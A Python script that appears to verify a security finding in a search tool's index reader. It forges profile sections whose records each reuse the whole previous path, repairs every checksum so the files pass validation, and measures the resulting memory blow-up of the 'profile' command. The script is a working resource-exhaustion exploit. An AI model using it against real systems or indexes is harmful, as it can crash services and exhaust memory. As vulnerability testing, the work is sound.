#!/usr/bin/env python3
"""S6-T28 verifier, second pass (T3): a crafted profile section whose records share the whole previous path.

`profile_section.open` allocates `shared + suffix` bytes for every record's path. A first record with a path of L
bytes, followed by N records of shared = previous length and a one-byte suffix (each sorts after the one before),
makes a section of about L + 20 N bytes that the reader turns into about N * L bytes of paths, before any record is
matched with the source section. Each case is a copy of section_attack.py's base index (WORK_OF_SECTION_ATTACK/base)
with the section replaced and every checksum mended; `/usr/bin/time -l` gives the peak memory of one `profile`.

    python3 -I prefix_amplification.py SECTION_ATTACK_WORK OUT SEARCHD
"""
import json
import re
import shutil
import struct
import subprocess
import sys
from pathlib import Path

src, out, binary = Path(sys.argv[1]) / "base", Path(sys.argv[2]), sys.argv[3]
out.mkdir()


def fnv(data, h=0xCBF29CE484222325):
    for b in data:
        h = ((h ^ b) * 0x100000001B3) & 0xFFFFFFFFFFFFFFFF
    return h


def varint(v):
    o = bytearray()
    while True:
        b = v & 0x7F
        v >>= 7
        o.append(b | (0x80 if v else 0))
        if not v:
            return bytes(o)


MAN = (src / "MANIFEST").read_bytes()
HL = 104 + (48 if int.from_bytes(MAN[10:12], "little") & 8 else 0) + (16 if int.from_bytes(MAN[10:12], "little") & 16 else 0)
META_AT = MAN.index(b'{"manifest_meta"')
META_LEN = int.from_bytes(MAN[META_AT - 4:META_AT], "little")
META = json.loads(MAN[META_AT:META_AT + META_LEN])
SEC = (src / META["profile"]["file"]).read_bytes()

# The fields of the writer's last record (e.log: kind log, no table): a record every check accepts.
r_at, prev, last_fields = 32, b"", None
def rv(b, at):
    v, s = 0, 0
    while True:
        x = b[at]; at += 1
        v |= (x & 0x7F) << s
        if not x & 0x80:
            return v, at
        s += 7
for _ in range(int.from_bytes(SEC[12:16], "little")):
    shared, r_at = rv(SEC, r_at)
    n, r_at = rv(SEC, r_at)
    r_at += n
    flag = SEC[r_at]; r_at += 1
    if flag == 1:
        _, r_at = rv(SEC, r_at)
    n, r_at = rv(SEC, r_at)
    last_fields = SEC[r_at:r_at + n]
    r_at += n
FIELDS = varint(len(last_fields)) + last_fields


def section(L, N):
    body = bytearray(varint(0) + varint(L) + b"h/" + b"a" * (L - 2) + b"\x00" + FIELDS)
    plen = L
    for _ in range(N):
        body += varint(plen) + varint(1) + b"a" + b"\x00" + FIELDS
        plen += 1
    head = b"HYBPRF01" + struct.pack("<HHIQ", 1, 0, N + 1, len(body))
    return head + struct.pack("<Q", fnv(head + bytes(body))) + bytes(body)


def bind(index, sec):
    name = META["profile"]["file"]
    (index / name).write_bytes(sec)
    meta = dict(META)
    meta["profile"] = {"file": name, "bytes": len(sec), "checksum": f"{int.from_bytes(sec[24:32], 'little'):016x}"}
    nm = json.dumps(meta, separators=(",", ":")).encode()
    m = bytearray(MAN[:META_AT - 4] + len(nm).to_bytes(4, "little") + nm + MAN[META_AT + META_LEN:])
    m[HL - 12:HL - 8] = (len(m) - HL).to_bytes(4, "little")
    m[HL - 8:HL] = fnv(bytes(m[:HL - 8]) + bytes(m[HL:])).to_bytes(8, "little")
    (index / "MANIFEST").write_bytes(bytes(m))


def peak(args):
    p = subprocess.run(["/usr/bin/time", "-l"] + args, capture_output=True, text=True)
    rss = int(re.search(r"(\d+)\s+maximum resident set size", p.stderr).group(1))
    real = float(re.search(r"([\d.]+) real", p.stderr).group(1))
    warn = re.findall(r'"code":"(\w+)","message":"[^"(]*\(?(\w*)', p.stdout)
    return p.returncode, rss, real, warn


base_rc, base_rss, base_real, base_warn = peak([binary, "profile", str(src), "h", "a.csv", "--json"])
print(f"base index (the writer's section): exit {base_rc}, peak {base_rss / 2**20:.1f} MiB, {base_real:.2f} s, warnings {base_warn}")
for L, N in [(4096, 1000), (65536, 1000), (65536, 4000), (262144, 4000)]:
    ix = out / f"L{L}-N{N}"
    shutil.copytree(src, ix)
    sec = section(L, N)
    bind(ix, sec)
    rc, rss, real, warn = peak([binary, "profile", str(ix), "h", "a.csv", "--json"])
    print(f"L={L} N={N}: section {len(sec) / 2**20:.2f} MiB, paths it decodes {(N * L + N * N // 2) / 2**20:.0f} MiB; "
          f"profile exit {rc}, peak {rss / 2**20:.1f} MiB, {real:.2f} s, warnings {sorted(set(warn))}")
    (ix / META["profile"]["file"]).unlink()
